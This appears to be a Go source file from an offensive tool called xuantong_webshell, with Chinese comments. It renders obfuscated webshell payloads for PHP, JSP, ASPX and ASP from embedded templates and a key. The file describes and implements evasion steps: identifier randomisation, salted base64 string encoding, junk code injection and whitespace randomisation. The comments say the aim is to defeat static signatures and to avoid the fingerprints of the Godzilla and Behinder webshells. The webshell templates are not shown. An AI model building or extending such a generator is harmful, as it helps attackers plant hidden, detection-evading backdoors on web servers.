// Package payload 是 xuantong_webshell 自己的载荷目录。
//
// 四种语言（PHP / JSP / ASPX / ASP）的入口代码、协议实现与生成期混淆器都在
// 这里，和哥斯拉/冰蝎引擎的 payload 目录完全隔离：本引擎不读取、不复用任何
// 其他引擎的模板、加密器或 loader 结构。
//
// 生成流程：
//
//	模板（assets/*.txt，含 {{KEY}} 占位） → 词法分析 → 标识符随机化
//	→ 字符串字面量编码（base64 + 每次随机 salt）→ 注入垃圾函数/语句
//	→ 空白随机化 → 交给 gen 套脚本外壳
//
// 因此同一密钥生成两次的产物也不相同，静态特征（函数名、字符串、缩进）每次
// 都变，且不会出现哥斯拉的 XOR/loader 特征。
package payload

import (
	"crypto/rand"
	"embed"
	"encoding/binary"
	"fmt"
	"strings"
)

//go:embed assets
var assets embed.FS

// Shell 是一种语言混淆后的载荷片段。
//
//	PHP/ASP：Body 是完整代码体（不含脚本标签）
//	JSP/ASPX：Decl 是声明块，Main 是请求处理块
type Shell struct {
	Decl string
	Main string
	Body string
}

// NewSeed 生成一次生成用的随机种子。
func NewSeed() int64 {
	var b [8]byte
	if _, err := rand.Read(b[:]); err != nil {
		return 0x5f3a91c7d2b4e608
	}
	return int64(binary.BigEndian.Uint64(b[:]) & 0x7fffffffffffffff)
}

// Render 生成指定语言的混淆载荷。
func Render(lang, key string, seed int64) (*Shell, error) {
	key = strings.TrimSpace(key)
	switch lang {
	case "php":
		src, err := asset("assets/php.txt")
		if err != nil {
			return nil, err
		}
		o := newObfuscator("php", seed)
		body := o.run(withKey(src, key))[0]
		return &Shell{Body: o.decoder() + "\n" + o.junkFuncs() + "\n" + o.junkStmt() + "\n" + body}, nil

	case "jsp":
		decl, err := asset("assets/jsp_decl.txt")
		if err != nil {
			return nil, err
		}
		main, err := asset("assets/jsp_main.txt")
		if err != nil {
			return nil, err
		}
		o := newObfuscator("java", seed)
		parts := o.run(withKey(decl, key), withKey(main, key))
		return &Shell{
			Decl: o.decoder() + "\n" + o.junkFuncs() + "\n" + parts[0],
			Main: o.junkStmt() + "\n" + parts[1],
		}, nil

	case "aspx":
		decl, err := asset("assets/aspx_decl.txt")
		if err != nil {
			return nil, err
		}
		main, err := asset("assets/aspx_main.txt")
		if err != nil {
			return nil, err
		}
		o := newObfuscator("cs", seed)
		parts := o.run(withKey(decl, key), withKey(main, key))
		return &Shell{
			Decl: o.decoder() + "\n" + o.junkFuncs() + "\n" + parts[0],
			Main: o.junkStmt() + "\n" + parts[1],
		}, nil

	case "asp":
		src, err := asset("assets/asp.txt")
		if err != nil {
			return nil, err
		}
		o := newObfuscator("vb", seed)
		body := o.run(withKey(src, key))[0]
		return &Shell{Body: o.decoder() + "\n" + o.junkFuncs() + "\n" + o.junkStmt() + "\n" + body}, nil
	}
	return nil, fmt.Errorf("不支持的脚本类型：%q", lang)
}

func asset(name string) (string, error) {
	b, err := assets.ReadFile(name)
	if err != nil {
		return "", fmt.Errorf("缺少载荷模板 %s：%w", name, err)
	}
	return string(b), nil
}

func withKey(s, key string) string { return strings.ReplaceAll(s, "{{KEY}}", key) }
